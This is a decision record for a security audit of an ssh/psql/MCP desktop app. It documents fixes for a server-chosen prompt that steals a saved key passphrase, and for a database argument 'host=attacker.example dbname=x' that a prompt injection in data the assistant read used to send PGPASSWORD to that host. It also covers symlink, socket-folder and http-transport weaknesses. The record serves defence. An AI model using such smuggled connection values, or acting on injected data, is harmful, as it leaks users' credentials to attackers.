# 0046 Security audit 2026-11-30: server prompts, psql database names, file links, socket owners, MCP transport
**Status:** accepted (2026-11-30) – tightens 0004/0022 (askpass), 0027 (read-only SQL), 0034 (remote MCP), 0037 (AI
file access); their decisions stay

**Context:** A full audit of the code (user's request) found ways around the safety rules. The two serious ones were
reproduced: (1) ssh hands a **keyboard-interactive** prompt to `SSH_ASKPASS` as `(user@host) <text>`, and the text is
chosen by the server. `askpass::kind` classified prompts by their words only, so a server that sent
`Enter passphrase for key '/Users/u/.ssh/id_ed25519': ` got the saved (and locally verified!) passphrase of that key
without a dialog. (2) The `database` argument of the MCP tools `query` / `browse_table` went straight to `psql -d`.
libpq reads a value with `=` as a connection string whose `host`/`port` **override** `-h`/`-p` –
`"host=attacker.example dbname=x"` (from a prompt injection in data the assistant read) sent `PGPASSWORD` to that
host (checked with psql 16). Smaller ones: local file sources followed symbolic links out of the shared folder;
another local user could create `/tmp/molecp-<uid>/` first and serve the sockets; remote MCP over plain `http://`;
a panic in the OAuth callback's percent decoding; curl used `http(s)_proxy`; every window could call every app
command; control sockets in `/tmp` from shared files; the `WWW-Authenticate` metadata URL could point anywhere.

**Decision:**
- **Askpass (1):** a prompt starting with `(…@…) ` is keyboard-interactive = server text: never `passphrase` (PIN)
  and never `hostKey`. Only ssh's own wording – starts with `Enter passphrase for ` / `Enter PIN for ` – is a key
  prompt; every other text that is neither a password nor a recognized code is asked like a **one-time code**
  (dialog only, never saved, never sent automatically). The responder re-checks: a `passphrase` request whose prompt
  is not ssh's wording is answered as a code (second line of defense). Self-test cases in `prompt_kinds`, rule test
  `server_prompt_never_gets_a_saved_pin`. Password accounts keep coming from ssh's `(user@host)` prefix.
  **Limit:** OpenSSH < 8.4 does not add the prefix – a server can then imitate ssh's prompts exactly. Settings →
  Requirements (Linux) marks such an ssh as missing with the reason (`askpass::MIN_OPENSSH`); macOS uses Homebrew's.
- **psql (2):** `-d` is always `dbname='<escaped>'` (`molecp_sql::client::dbname_conninfo`) – a name is only ever a
  database name, wherever it comes from (MCP, Data tab, catalog).
- **Files:** `read_file` / `file_info` / `list_files` of a local folder refuse a path that passes a symbolic link
  below the root (`no_symlink_below`, `symlink_metadata` per component); the root itself may be a link.
- **Sockets:** `peer::bind_private` uses a folder only when it belongs to this user or root **and** nobody else can
  replace entries there – no group/other write bit, or the sticky bit like `/tmp` (`trusted_dir`,
  `only_owner_replaces`; addendum 2026-12-01: owner alone was not enough – a root-owned world-writable folder without
  sticky bit passed). A link to the folder counts when the link and its target pass (macOS `/tmp` → `/private/tmp`).
  Root as owner is no escalation: the app never runs as root and only *uses* the folder; clients connect with `peer::connect_own` (server must run as this user). The std-only askpass helper
  checks socket file + folder owner against `/proc/self` (no `/proc` = macOS per-user temp folder, not needed).
- **Remote MCP transport:** `http://` to another machine without a tunnel is a **warning**
  (`connections::is_unencrypted_mcp_url`): import review risk, Settings → MCP card, connection editor hint. Where no
  warning can be shown – the login endpoints from the server's metadata – it is **enforced**: authorization, token
  and registration endpoints must be https, loopback, or http on the MCP server's own host when its URL is http
  already (`remote::login_endpoint_allowed`). The resource metadata named in `WWW-Authenticate` must have the MCP
  URL's origin (`remote::same_origin`) – no fetches of arbitrary (internal) URLs. curl runs with `noproxy = "*"`.
- **Windows:** `dialog-*` windows (askpass, MCP approval – they show text ssh or an MCP client chose) may only call
  `dialog_get`, `dialog_answer`, `app_info` (`window_may_call` in the app's invoke handler). A full per-window
  Tauri ACL for all ≈300 commands stays in the backlog.
- **Control sockets from shared files:** `control.path` outside `~/` / `%d/` is an import review risk (ssh does not
  check who owns a control socket); not refused – existing team files use `/tmp/…`.
- `percent_decode` works on bytes (a multi-byte character after `%` panicked).

**Consequences:** keyboard-interactive prompts that are not passwords (e.g. "Enter your PIN" of a RADIUS token) are
never saved – asked every time like codes. A local folder that relies on links inside it must share the link targets
as own sources. A team MCP server on http needs https or a tunnel to lose the warning.

**Rejected:** refusing http MCP URLs outright (internal test servers speak http; the user chose a warning);
checking the ssh version on every login (the Requirements check names the problem once); copying the Tauri ACL for
every window now (large, unverifiable here – the exposed windows are covered).
